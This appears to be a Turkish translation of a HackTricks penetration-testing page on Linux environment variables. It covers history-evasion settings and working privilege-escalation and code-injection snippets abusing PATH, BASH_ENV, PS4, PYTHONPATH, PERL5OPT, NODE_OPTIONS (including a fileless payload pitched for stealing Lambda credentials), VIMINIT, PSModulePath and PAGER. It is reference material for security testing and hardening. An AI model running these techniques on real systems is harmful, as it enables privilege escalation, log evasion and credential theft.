# <span class="translation-source-anchor" id="linux-environment-variables"></span>Linux Ortam Değişkenleri

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>Genel değişkenler

Genel değişkenler **devralınır** ve **alt süreçlere** aktarılır.

Geçerli oturumunuz için şu şekilde genel bir değişken oluşturabilirsiniz:

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

Bu değişkene geçerli oturumlarınızdan ve bunların alt süreçlerinden erişilebilir.

Bir değişkeni şu şekilde **kaldırabilirsiniz** :

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>Yerel değişkenler

**Yerel değişkenlere** yalnızca **geçerli kabuk/komut dosyası** tarafından **erişilebilir** .

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>Geçerli değişkenleri listeleme

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

`/proc/*/environ` içeriğindeki değerler **NUL ile ayrılmıştır**, bu nedenle aşağıdaki yöntemleri okumak genellikle daha kolaydır:

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

Devralınan ortamlarda **kimlik bilgileri** veya **ilginç hizmet yapılandırmaları** arıyorsanız [Linux Sızma Sonrası](../post-exploitation/README.md) bölümüne de göz atın.

## <span class="translation-source-anchor" id="common-variables"></span>Yaygın değişkenler

Kaynak: [https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/).<sup>[[5]](#references)</sup>

- **DISPLAY** – **X** tarafından kullanılan ekran. Bu değişken genellikle **:0.0** olarak ayarlanır; bu da geçerli bilgisayardaki ilk ekran anlamına gelir.
- **EDITOR** – kullanıcının tercih ettiği metin düzenleyicisi.
- **HISTFILESIZE** – geçmiş dosyasındaki en fazla satır sayısı.
- **HISTSIZE** – kullanıcı oturumunu bitirdiğinde geçmiş dosyasına eklenen satır sayısı.
- **HOME** – ana dizininiz.
- **HOSTNAME** – bilgisayarın ana bilgisayar adı.
- **LANG** – geçerli diliniz.
- **MAIL** – kullanıcının posta kuyruğunun konumu. Genellikle **/var/spool/mail/USER**.
- **MANPATH** – kılavuz sayfalarının aranacağı dizinlerin listesi.
- **OSTYPE** – işletim sisteminin türü.
- **PS1** – bash'teki varsayılan komut istemi.
- **PATH** – yalnızca dosya adını belirterek ve göreli ya da mutlak yol kullanmadan çalıştırmak istediğiniz ikili dosyaları içeren tüm dizinlerin yollarını tutar.
- **PWD** – geçerli çalışma dizini.
- **SHELL** – geçerli komut kabuğunun yolu (örneğin, **/bin/bash**).
- **TERM** – geçerli terminal türü (örneğin, **xterm**).
- **TZ** – saat diliminiz.
- **USER** – geçerli kullanıcı adınız.

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>Bilgisayar korsanlığı açısından ilginç değişkenler

Her değişken aynı derecede kullanışlı değildir. Saldırgan bakış açısından **arama yollarını**, **başlangıç dosyalarını**, **dinamik bağlayıcının davranışını** veya **denetim/günlük kaydını** değiştiren değişkenlere öncelik verin.

### **HISTFILESIZE**

**Bu değişkenin değerini 0 olarak değiştirin**; böylece **oturumunuzu sonlandırdığınızda** **geçmiş dosyası** (\~/.bash_history) **0 satıra kısaltılır**.

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

**Bu değişkenin değerini 0 olarak değiştirin**; böylece komutlar **bellekteki geçmişte tutulmaz** ve **geçmiş dosyasına** (\~/.bash_history) yazılmaz.

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

**Bu değişkenin değeri `ignorespace` veya `ignoreboth` olarak ayarlanırsa**, başına fazladan bir boşluk eklenen hiçbir komut geçmişe kaydedilmez.

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

**Geçmiş dosyasını** **`/dev/null`** olarak ayarlayın veya değişkeni tamamen kaldırın. Bu genellikle yalnızca geçmiş boyutunu değiştirmekten daha güvenilirdir.

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### <span class="translation-source-anchor" id="http_proxy--https_proxy"></span>http_proxy ve https_proxy

İşlemler, **http veya https** üzerinden internete bağlanmak için burada belirtilen **proxy'yi** kullanır.

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### <span class="translation-source-anchor" id="all_proxy--no_proxy"></span>all_proxy ve no_proxy

- `all_proxy`: bu ayarı dikkate alan araçlar/protokoller için varsayılan proxy.
- `no_proxy`: doğrudan bağlanması gereken ana makineler/alan adları/CIDR'ler için atlama listesi.

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

Araca bağlı olarak küçük ve büyük harfli biçimlerin ikisi de kullanılabilir (`http_proxy`/`HTTP_PROXY`, `no_proxy`/`NO_PROXY`).

### <span class="translation-source-anchor" id="ssl_cert_file--ssl_cert_dir"></span>SSL_CERT_FILE ve SSL_CERT_DIR

İşlemler, **bu ortam değişkenlerinde** belirtilen sertifikalara güvenir. Bu, **`curl`**, **`git`**, Python HTTP istemcileri veya paket yöneticileri gibi araçların saldırganın denetimindeki bir CA'ya güvenmesini sağlamak için kullanışlıdır (örneğin, araya giren bir proxy'yi meşru göstermek için).

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

Ayrıcalıklı bir sarmalayıcı/betik komutları **mutlak yollar olmadan** çalıştırıyorsa, `PATH` içindeki **saldırganın kontrolündeki ilk dizin** kazanır. Bu, `sudo`, cron işleri, kabuk sarmalayıcıları ve özel SUID yardımcı programlarında görülen birçok **PATH ele geçirme** saldırısının temelidir. `env_keep+=PATH`, zayıf `secure_path` ayarlarını veya `tar`, `service`, `cp`, `python` vb. komutları adlarıyla çağıran sarmalayıcıları arayın.

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

`PATH`'i kötüye kullanan tam ayrıcalık yükseltme zincirleri için [Linux Ayrıcalık Yükseltme](linux-privilege-escalation/README.md) sayfasına bakın.

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME ve XDG_CONFIG_HOME**

`HOME` yalnızca bir dizin başvurusu değildir: birçok araç `$HOME` veya `$XDG_CONFIG_HOME` konumlarından **nokta dosyalarını**, **eklentileri** ve **kullanıcıya özel yapılandırmaları** otomatik olarak yükler. Ayrıcalıklı bir iş akışı bu değerleri koruyorsa, **yapılandırma enjeksiyonu** ikili dosya ele geçirmeden daha kolay olabilir.

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

İlgi çekici hedefler arasında `.gitconfig`, `.wgetrc`, `.curlrc`, `.inputrc`, `.pythonrc.py` ve `.terraformrc` gibi araca özel dosyalar bulunur.

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD, LD_LIBRARY_PATH ve LD_AUDIT**

Bu değişkenler **dinamik bağlayıcıyı** etkiler:

- `LD_PRELOAD`: ek paylaşımlı nesnelerin önce yüklenmesini zorlar.
- `LD_LIBRARY_PATH`: kitaplık arama dizinlerini öne ekler.
- `LD_AUDIT`: kitaplık yüklemesini ve sembol çözümlemesini izleyen denetçi kitaplıklarını yükler.

Ayrıcalıklı bir komut bunları koruyorsa, **kancalama**, **araçlandırma** ve **ayrıcalık yükseltme** için son derece değerlidirler. **Güvenli yürütme** kipinde (`AT_SECURE`; ör. setuid/setgid/yetenekler), yükleyici bu değişkenlerin çoğunu siler veya kısıtlar. Ancak bu erken yükleyici aşamasındaki ayrıştırıcı hataları yine de ciddi etkiye sahiptir; çünkü hedef programdan **önce** çalışırlar.<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES`, glibc'nin başlangıçtaki davranışını değiştirir (örneğin ayırıcı ayarlarını) ve açıklardan yararlanma laboratuvarlarında çok kullanışlıdır. Güvenlik açısından da önemlidir; çünkü **dinamik yükleyici bunu çok erken ayrıştırır**. 2023'teki **Looney Tunables** hatası, yükleyicide ayrıştırılan tek bir ortam değişkeninin SUID programlarına karşı **yerel ayrıcalık yükseltme olanağına** dönüşebileceğini hatırlattı.<sup>[[6]](#references)</sup>

CVE-2023-4911 için **kurulu dağıtım paketi sürümünü** üreticisinin düzeltilmiş sürümüyle karşılaştırın ve yeni işlemler tarafından gerçekten hangi yükleyicinin kullanıldığını doğrulayın. Yalnızca üst kaynak sürüm dizesine güvenmek doğru değildir: Debian, etkilenen ayrıştırıcıyı 2.31 paketine geriye dönük olarak ekledi; diğer dağıtımlar ise üst kaynak sürüm numarasını değiştirmeden düzeltmeleri geriye taşıdı. Uygulanabilir bir ayrıcalık geçişi için ayrıca kimlik değişikliği `NoNewPrivs`, `nosuid` bağlaması veya başka bir azaltım tarafından engellenmeyen, ayrıcalıklı ve çalıştırılabilir bir hedef gerekir. Pasif keşif sırasında hatalı biçimlendirilmiş bir `GLIBC_TUNABLES` çökme sondası çalıştırmaktan kaçının. Sürüme özgü uygulanabilirlik için [Ubuntu izleyicisine](https://ubuntu.com/security/CVE-2023-4911), [Debian izleyicisine](https://security-tracker.debian.org/tracker/CVE-2023-4911) ve [Red Hat güvenlik duyurusuna](https://access.redhat.com/security/cve/cve-2023-4911) bakın; Ubuntu'nun [güvenlik bildirimi](https://ubuntu.com/security/notices/USN-6409-1) güncellemeden sonra yeniden başlatma da gerektiriyor.

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV ve ENV**

**Bash** **etkileşimsiz** olarak başlatılırsa, hedef betiği çalıştırmadan önce `BASH_ENV`'i denetler ve belirtilen dosyayı kaynak olarak yükler. Bash `sh` olarak çağrıldığında veya POSIX tarzı etkileşimli kipte, `ENV` değişkenine de başvurulabilir. Ortam değişkenlerinin saldırganın denetiminde olması durumunda, bir kabuk sarmalayıcısını kod çalıştırma aracına dönüştürmenin klasik bir yoludur.

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Bash, **gerçek ve etkin kimlikler farklı** olduğunda bu başlangıç dosyalarını yok sayar; `-p` etkin kimliği korur ancak bu başlangıç dosyalarını etkinleştirmez. Bu nedenle kesin davranış, sarmalayıcının kabuğu nasıl çağırdığına bağlıdır. Bash'i başlatmadan **önce** `setuid()`/`setgid()` çağıran ayrıcalıklı sarmalayıcılara dikkat edin: kimlikler yeniden eşitlendiğinde Bash, normalde yok sayacağı `BASH_ENV`, `ENV` ve ilgili kabuk durumuna güvenebilir.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 ve SHELLOPTS (xtrace)**

Bash, **xtrace** etkin durumdayken `PS4`'ü genişletir ve izlenen her komuttan önce yazdırır. `PS4` bir istem gibi genişletildiğinden, içindeki **komut ikamesi** yürütülür. Önemli nokta şu ki, xtrace yalnızca ortamdan `SHELLOPTS=xtrace` dışa aktarılarak etkinleştirilebilir — komut satırında `-x` kullanmak gerekmez — bu nedenle kurbanın çalıştırdığı herhangi bir Bash betiği kod çalıştırmaya dönüşür.<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

`PS4`, xtrace etkin olana kadar hiçbir şey yapmaz (`SHELLOPTS=xtrace`, `set -x` veya `bash -x`); ayrıcalıklı/setuid bağlamlarında Bash, `BASH_ENV` gibi `SHELLOPTS`'u da temizler.

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH, PYTHONHOME, PYTHONSTARTUP, PYTHONINSPECT ve PYTHONBREAKPOINT**

Bu değişkenler Python'un başlatılma biçimini değiştirir:

- `PYTHONPATH`: içe aktarma arama yollarını öne ekler.
- `PYTHONHOME`: standart kitaplık ağacının konumunu değiştirir.
- `PYTHONSTARTUP`: etkileşimli istemden önce bir dosyayı yürütür.
- `PYTHONINSPECT=1`: bir betik tamamlandıktan sonra etkileşimli kipe geçer.
- `PYTHONBREAKPOINT`: kod `breakpoint()`'e ulaştığında `package.module.callable` çağrılır (ve modülü içe aktarılır).<sup>[[8]](#references)</sup>

Denetlenebilir bir ortamla Python'ı çağıran bakım betiklerine, hata ayıklayıcılara, kabuklara ve sarmalayıcılara karşı kullanışlıdırlar. `python -E` ve `python -I`, tüm `PYTHON*` değişkenlerini yok sayar.

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

Yakın tarihli gerçek dünya örneklerinden biri, 2024'te Ubuntu/Debian sistemlerini etkileyen **needrestart** LPE'siydi: root sahibi tarayıcı, ayrıcalıksız bir sürecin `PYTHONPATH` değişkenini `/proc/<PID>/environ` üzerinden kopyaladı ve ardından Python'ı çalıştırdı. Yayımlanan istismar, saldırganın denetimindeki yola `importlib/__init__.so` yerleştirerek Python'ın kendi başlatma işlemi sırasında, yardımcının sabit kodlanmış betiği önem kazanmadan önce saldırgan kodunu çalıştırmasını sağladı.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT ve PERL5LIB**

Perl'de de aynı derecede kullanışlı başlangıç değişkenleri vardır:

- `PERL5LIB`: kütüphane dizinlerini başa ekler.
- `PERL5OPT`: her `perl` komut satırında bulunuyormuş gibi anahtarlar ekler.

Bu, **otomatik modül yüklemesini** zorlayabilir veya hedef betik ilginç bir şey yapmadan önce yorumlayıcının davranışını değiştirebilir. Perl bu değişkenleri **taint / setuid / setgid** bağlamlarında yok sayar; ancak normal root yetkisiyle çalışan sarmalayıcılar, CI işleri, yükleyiciler ve özel sudoers kuralları için hâlâ büyük önem taşırlar.

Bir sudo kuralı ortam değişkenlerinin üzerine yazılmasına izin veriyorsa ve ayrıcalıklı komut sonunda Perl'i başlatıyorsa, `PERL5DB` değişkenini de inceleyin. Perl belgelerinde, `PERL5OPT=-d` ayarının hata ayıklayıcıyı başlattığı ve Perl çıplak bir `-d` anahtarıyla başladığında `PERL5DB` değişkeninin hata ayıklayıcı başlatma kodunu sağladığı belirtilir. Yalnızca `PERL5LIB` ve `PERLLIB` değişkenlerini kaldırmak bu yolu ortadan kaldırmaz. Değişkenlerin sudo'dan ve sarmalayıcıdan geçmesi, ayrıca Perl sürecinin taint veya set-ID işleme nedeniyle bunları yok saymaması gerekir; envanter çıkarırken ayrıcalıklı yardımcı programı çalıştırmadan kuralı ve yürütme zincirini aynen inceleyin. [perlrun'ın ortam değişkenleri başvurusuna](https://perldoc.perl.org/perlrun#ENVIRONMENT) bakın.

Perl'ün yerleşik [`@INC` arama yolu](https://perldoc.perl.org/perlvar#@INC), ortam değişkenleri korunmasa bile başka bir modül güven sınırıdır. Ayrıcalıklı bir Perl süreci için, gerçek bir `use` veya `require` ifadesini çözümlenen modül adı, arama sırası ve daha düşük ayrıcalıklı bir kullanıcının aranan bir dizinde bu modülü oluşturma ya da değiştirme olanağıyla ilişkilendirin. Bir kütüphane dizininin yazılabilir olması tek başına ayrıcalıklı sürecin oradan kod yükleyeceğini göstermez.

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS`, ortam değişkenini devralan her `node` sürecine **Node.js CLI bayraklarını** başa ekler. Bu özelliği sarmalayıcılara, CI işlerine, Electron yardımcılarına ve sonunda Node'u çalıştıran sudo kurallarına karşı kullanışlı kılar. Saldırganlar açısından en ilgi çekici bayraklar genellikle şunlardır:

- `--require <file>`: hedef betikten önce bir CommonJS dosyasını önyükler.
- `--import <module>`: hedef betikten önce bir ES modülünü önyükler.

Node, `NODE_OPTIONS` içinde bazı tehlikeli bayrakları reddeder; ancak `--require` ve `--import` açıkça izin verilen bayraklardır ve normal komut satırı bağımsız değişkenlerinden **önce** işlenirler.<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>`data:` URL'siyle dosyasız önyükleme

`NODE_OPTIONS` ayarını belirleyebildiğiniz ancak hedefte **dosya yazamadığınız** durumlarda (salt okunur dosya sistemi, kısıtlı API, sunucusuz çalışma zamanı vb.), `--import` bir `data:text/javascript,` URL'sini kabul eder; böylece yükün tamamı ortam değişkeninin içinde taşınır. JavaScript **tamamen URL kodlamalı** olmalıdır: Node değeri URL olarak ayrıştırdığından, kodlanmamış herhangi bir boşluk (veya başka bir karakter) yükü keser ve `SyntaxError` hatasına yol açar. Bu yöntem, `--import` seçeneğinin `NODE_OPTIONS` izin listesinde bulunduğu Node 20.6 ve sonraki sürümlerde çalışır.<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> Bu, işlevleri Node çalıştıran **yönetilen bulut çalışma zamanlarında** `NODE_OPTIONS` denetimini RCE'ye dönüştürmenin yaygın bir yoludur. Örneğin, yalnızca bir Lambda'nın yapılandırmasını değiştirebilen bir saldırgan (`lambda:UpdateFunctionConfiguration`, `iam:PassRole` yetkisi olmadan, kod güncellemesi yapmadan) işlev içinde kod çalıştırmak ve yürütme rolünün kimlik bilgilerini çalmak için `NODE_OPTIONS=--import data:text/javascript,<payload>` ekleyebilir. Enjekte edilen modül, işleyiciden **önce** çalışır; işleyici daha sonra normal şekilde çalışmaya devam eder.

`NODE_OPTIONS` değişkenini dolaylı olarak ayarlayan uzaktan gadget zincirleri (örneğin, prototip kirletme yoluyla RCE) için [bu diğer sayfaya](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md) bakın.

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB ve RUBYOPT**

Ruby'de de aynı türden başlangıçta kötüye kullanım yöntemleri bulunur:

- `RUBYLIB`: Ruby'nin yükleme yolunun başına dizinler ekler.
- `RUBYOPT`: Her `ruby` çağrısına `-r` gibi komut satırı seçenekleri ekler.

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

2024'teki **needrestart** güvenlik açıkları, bunun yalnızca laboratuvarda işe yarayan bir numara olmadığını gösterdi: `PYTHONPATH` kötüye kullanımına açık olan aynı kök sahibi yardımcı program, saldırganın kontrolündeki bir `RUBYLIB` ile Ruby çalıştırmaya da zorlanabiliyor ve saldırganın dizininden `enc/encdb.so` yükleyebiliyordu.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT ve EXINIT**

Vim/Neovim, normal başlangıç sırasında `VIMINIT` (veya yedek olarak `EXINIT`) içinde yer alan Ex komutlarını çalıştırır. Ex komutları arasında `:!cmd` ve `:call system(...)` bulunur; dolayısıyla bu değişkeni kontrol eden biri, kurban Vim'i her açtığında kod çalıştırabilir (kök yetkili `sudo vim`, `crontab -e`, `visudo`, `git`/`less` aracılığıyla `$EDITOR` başlatılması vb.).<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

Toplu iş modu (`vim -es`/`-Es`) bu değişkenleri atlar; ancak normal etkileşimli başlangıçta bunlar çalıştırılır.

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell (pwsh): PSModulePath, DOTNET_STARTUP_HOOKS ve CLR profil oluşturucusu**

PowerShell Core (`pwsh`) Linux/macOS'ta (ve Windows'ta) çalışır ve bir **.NET uygulamasıdır**; bu nedenle devralınmış bir ortamla yapılan her `pwsh` çağrısında çeşitli ortam değişkenleri kod çalıştırılmasına yol açabilir. Bu durum, `pwsh` çağıran cron/systemd işleri, CI çalıştırıcıları ve ayrıcalıklı sarmalayıcılar için kullanışlıdır.

- `PSModulePath`: PowerShell, bu listedeki her dizinde `.psd1`/`.psm1` modüllerini özyinelemeli olarak arar ve dışa aktardığı bir komuta ilk kez başvurulduğunda modüllerden birini **otomatik olarak yükler** . Bir dizini listenin başına eklediğinizde, modülünüzün en üst düzey kodu içe aktarma sırasında çalışır; çözümleme sırası *Takma ad → İşlev → Cmdlet* olduğundan, dışa aktarılan bir işlev kurbanın çağırdığı yerleşik bir cmdlet'i bile gölgeleyebilir.<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`: Başlangıçta çalıştırılan `powershell/Microsoft.PowerShell_profile.ps1` dosyasının konumunu değiştirir (`-NoProfile` kullanılmadığı sürece).
- `DOTNET_STARTUP_HOOKS`: `StartupHook.Initialize()` yöntemi `Main`'den önce çalışan yönetilen derleme (tüm .NET uygulamaları tarafından paylaşılır).
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`: CLR profil oluşturma API'si, başlangıçta saldırganın kitaplığını sürece yükler (yol değişkenleri kayıt defterine göre önceliklidir; `DOTNET_*` daha yeni takma addır). Windows PowerShell 5.1'de (.NET Framework) `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH` kullanın. MITRE ATT&CK T1574.012.<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

Windows'ta `PSExecutionPolicyPreference=Bypass`, ek olarak "imzasız betikler engellenir" korumasını devre dışı bırakarak yerleştirilmiş bir profilin/modülün gerçekten çalışmasını sağlar. Tam PoC'ler için ilgili sayfaya bakın:

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER, MANPAGER, GIT_PAGER, GIT_EDITOR ve LESSOPEN**

Bazı araçlar ortam değişkeninden yalnızca bir yol okumakla kalmaz; değeri bir **kabuk**, **düzenleyici** veya **girdi ön işlemcisine** aktarır. Bu nedenle, ayrıcalıklı bir sarmalayıcı `git`, `man`, `less` veya benzeri metin görüntüleyicileri çalıştırdığında aşağıdaki değişkenler özellikle dikkate değerdir:

- `PAGER`, `MANPAGER`, `GIT_PAGER`: sayfalayıcı komutunu seçer.
- `GIT_EDITOR`, `VISUAL`, `EDITOR`: genellikle bağımsız değişkenlerle birlikte düzenleyici komutunu seçer.
- `LESSOPEN`, `LESSCLOSE`: `less` bir dosyayı açtığında çalıştırılacak ön/son işlemcileri tanımlar.

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Git ayrıca diske dokunmadan `GIT_CONFIG_COUNT`, `GIT_CONFIG_KEY_<n>`, ve `GIT_CONFIG_VALUE_<n>` aracılığıyla **yalnızca ortam değişkenleriyle yapılandırma eklemeyi** destekler:

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

İstismar sonrası bakış açısından, devralınan ortamların çoğu zaman **kimlik bilgileri**, **proxy ayarları**, **hizmet belirteçleri** veya **bulut anahtarları** içerdiğini de unutmayın. [Linux İstismar Sonrası](../post-exploitation/README.md) sayfasında `/proc/<PID>/environ` ve `systemd` `Environment=` aramalarına bakın.

### PS1

İsteminizin görünümünü değiştirir.

[**Bu bir örnektir**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT ve PERL5LIB - PS1: Bu bir örnektir](<../images/image (897).png>)

Normal kullanıcı:

![PERL5OPT ve PERL5LIB - PS1: Arka planda çalışan bir, iki ve üç iş](<../images/image (740).png>)

Arka planda çalışan bir, iki ve üç iş:

![PERL5OPT ve PERL5LIB - PS1: Arka planda çalışan bir, iki ve üç iş](<../images/image (145).png>)

Arka planda çalışan bir iş, durdurulmuş bir iş ve düzgün tamamlanmamış son komut:

![PERL5OPT ve PERL5LIB - PS1: Arka planda çalışan bir iş, durdurulmuş bir iş ve düzgün tamamlanmamış son komut](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [GNU Bash Kılavuzu - Bash Başlangıç Dosyaları](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - needrestart içindeki LPE'ler](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Node.js CLI belgeleri - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [Yaygın ortam değişkenleri - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911: Looney Tunables - glibc'nin ld.so'sunda Yerel Ayrıcalık Yükseltmesi - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [GNU Bash Kılavuzu - Bash Değişkenleri (`PS4`) ve Set Yerleşik Komutu (`xtrace`/`SHELLOPTS`)](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - Yerleşik breakpoint() ve PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Vim belgeleri - starting.txt (`VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [10] [PSModulePath ve PowerShell modülünün otomatik yüklenmesi hakkında](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [.NET hata ayıklama ve profil oluşturma yapılandırma ayarları (`CORECLR_`/`DOTNET_`/`COR_` profil oluşturucu değişkenleri)](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
